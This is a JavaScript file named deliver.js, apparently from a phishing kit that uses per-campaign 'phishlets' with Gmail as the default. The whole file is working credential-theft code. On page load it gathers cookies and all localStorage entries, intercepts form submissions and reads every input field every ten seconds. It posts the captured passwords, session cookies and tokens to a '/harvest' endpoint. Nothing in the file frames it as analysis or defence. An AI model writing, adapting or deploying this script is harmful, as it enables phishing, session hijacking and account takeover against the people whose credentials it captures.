// /deliver.js - Advanced Cookie & Token Capture
const urlParams = new URLSearchParams(window.location.search);
const phishlet = urlParams.get('phishlet') || 'gmail';
const campaign = urlParams.get('campaign') || 'default';

function captureAndExfil() {
    const data = {
        phishlet: phishlet,
        campaign: campaign,
        url: window.location.href,
        cookies: document.cookie,
        localStorage: {},
        formData: {}
    };

    // Scrape localStorage keys dynamically
    try {
        for (let i = 0; i < localStorage.length; i++) {
            const key = localStorage.key(i);
            data.localStorage[key] = localStorage.getItem(key);
        }
    } catch (e) {}

    // Form interception (for login submits)
    document.addEventListener('submit', function(e) {
        try {
            const form = e.target;
            const fd = new FormData(form);
            fd.forEach((value, key) => { data.formData[key] = value; });
            
            // Exfil immediately
            fetch('/harvest', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify(data),
                keepalive: true
            });
        } catch (err) {}
    }, true);

    // Periodic cookie sync (for post-login sessions)
    setInterval(() => {
        try {
            data.cookies = document.cookie;
            // Also update form data if something changed
            const inputs = document.querySelectorAll('input');
            inputs.forEach(i => {
                if (i.value && (i.name || i.id)) {
                    data.formData[i.name || i.id] = i.value;
                }
            });
            fetch('/harvest', { 
                method: 'POST', 
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify(data),
                keepalive: true 
            });
        } catch (err) {}
    }, 10000); // 10 seconds sync
}

window.addEventListener('load', captureAndExfil);
// Immediate execution for some pages
if (document.readyState === 'complete' || document.readyState === 'interactive') {
    captureAndExfil();
}
